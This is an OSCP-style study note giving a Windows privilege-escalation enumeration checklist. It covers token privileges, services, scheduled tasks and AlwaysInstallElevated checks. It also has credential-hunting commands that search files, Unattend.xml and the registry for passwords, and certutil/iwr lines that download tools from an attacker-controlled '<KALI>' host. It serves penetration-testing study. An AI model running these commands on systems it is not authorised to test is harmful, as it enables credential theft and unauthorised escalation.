---
tags: [oscp, privesc, windows, enumeration, methodology]
aliases: [Windows Enumeration, WinPEAS, Windows Enum Methodology]
---

# :LiSearch: Windows Enumeration Methodology

Back to [[00 - Windows PrivEsc MOC]]

> [!abstract] Principle
> PrivEsc is an **enumeration problem**, not an exploitation problem. The vulnerability is almost always already there — you just have to find it. Be systematic, not random.

## Phase 0 — Who am I & what can I do

```cmd
whoami

:: ** PRIORITY ** token privileges (SeImpersonate etc.)
whoami /priv

:: group memberships (is user in a special group?)
whoami /groups

whoami /all

echo %username%

:: groups, last logon, password info
net user %username%
```
> [!tip] `whoami /priv` is the single most important command. If you see `SeImpersonatePrivilege`, `SeAssignPrimaryTokenPrivilege`, `SeBackupPrivilege`, `SeRestorePrivilege`, `SeTakeOwnershipPrivilege`, or `SeDebugPrivilege` **Enabled**, jump to [[03 - Token Privileges Overview]].

## Phase 1 — System information

```cmd
:: OS, build, hotfixes, arch
systeminfo

hostname

systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"

:: patches installed
wmic qfe get Caption,Description,HotFixID,InstalledOn

:: x86 vs AMD64
echo %PROCESSOR_ARCHITECTURE%
```
> [!note] Save `systeminfo` output — you feed OS version + hotfixes into kernel-exploit suggesters. See [[05 - Scheduled Tasks Startup and Kernel]].

## Phase 2 — Users, groups, and other sessions

```cmd
:: all local users
net user

:: all groups
net localgroup

:: who is admin
net localgroup administrators

:: logged-on users
query user

:: password policy / lockout
net accounts
```

## Phase 3 — Network (pivoting & internal services)

```cmd
ipconfig /all

arp -a

route print

:: listening ports → internal-only services?
netstat -ano

netstat -ano | findstr LISTENING
```
> [!tip] A service bound to `127.0.0.1` only (not reachable externally) is a classic local-privesc target — think local DB, admin panel.

## Phase 4 — Services (huge category)

```cmd
:: List running services
net start

wmic service list brief

sc query

:: Service binary paths + find unquoted paths
wmic service get Name,DisplayName,PathName,StartMode | findstr /i /v "C:\Windows\\" | findstr /i /v """

:: Permissions on a service (needs accesschk.exe)
accesschk.exe /accepteula -uwcqv "Everyone" *

accesschk.exe /accepteula -uwcqv %username% *

accesschk.exe /accepteula -uwcqv "Authenticated Users" *
```
Full exploitation → [[00 - Service Misconfigs Index]].

## Phase 5 — Installed software & scheduled tasks

```cmd
:: Installed programs (32 & 64-bit)
wmic product get name,version

dir "C:\Program Files"

dir "C:\Program Files (x86)"

:: Scheduled tasks
schtasks /query /fo LIST /v

schtasks /query /fo LIST /v | findstr /i "taskname author run"
```
→ [[05 - Scheduled Tasks Startup and Kernel]]

## Phase 6 — Credential & file hunting

```cmd
:: Search filesystem for passwords
findstr /si password *.txt *.ini *.config *.xml

findstr /si password *.*

dir /s *pass* == *cred* == *vnc* == *.config*

:: Common juicy files
type C:\Windows\Panther\Unattend.xml

type C:\Windows\Panther\Unattended.xml

type C:\Windows\System32\sysprep\sysprep.xml

:: Registry autologon / stored
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"

reg query HKLM /f password /t REG_SZ /s

:: saved credentials → runas /savecred
cmdkey /list
```
Full techniques → [[04 - Windows Credential Hunting]].

## Phase 7 — AlwaysInstallElevated check

```cmd
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```
> [!tip] If **both** return `0x1`, any `.msi` runs as SYSTEM → [[00 - Service Misconfigs Index]].

## :LiBot: Automated enumeration

> [!abstract] Run an automated script, but understand its output
> winPEAS/Seatbelt find things fast, but you must know *why* each finding matters. Use them to confirm/accelerate manual enum, not replace understanding.

| Tool | Use | Run |
|------|-----|-----|
| **winPEAS** | All-in-one, color-coded | `winPEASx64.exe` / `winPEASany.exe` |
| **PowerUp.ps1** | PowerShell, service/registry checks | `. .\PowerUp.ps1; Invoke-AllChecks` |
| **Seatbelt** | C#, deep host survey | `Seatbelt.exe -group=all` |
| **Sherlock / Watson** | Missing-patch → kernel exploits | PowerShell |
| **accesschk.exe** | Object permissions (Sysinternals) | see Phase 4 |

### Transfer tools to target
```powershell
:: PowerShell download
iwr -uri http://<KALI>/winPEASx64.exe -outfile wp.exe

:: certutil
certutil -urlcache -f http://<KALI>/winPEASx64.exe wp.exe

:: SMB (host share from kali: impacket-smbserver share . -smb2support)
copy \\<KALI>\share\winPEASx64.exe .
```
> [!tip] winPEAS highlights findings in **red/yellow** = high interest. Cross-reference each against the category notes.

## :LiCircleCheck: Enumeration checklist

- [ ] `whoami /priv` and `/groups` reviewed → special privilege? ([[03 - Token Privileges Overview]])
- [ ] `systeminfo` saved (OS + hotfixes)
- [ ] Services: unquoted paths? weak perms? ([[00 - Service Misconfigs Index]])
- [ ] AlwaysInstallElevated both = 1?
- [ ] Scheduled tasks pointing at writable binaries? ([[05 - Scheduled Tasks Startup and Kernel]])
- [ ] Credentials in files / registry / cmdkey? ([[04 - Windows Credential Hunting]])
- [ ] Internal-only listening ports? (pivot)
- [ ] winPEAS run and red flags triaged
- [ ] Missing patches → kernel exploit candidate?

Decision flow and commands condensed → [[99 - Windows PrivEsc Playbook]].
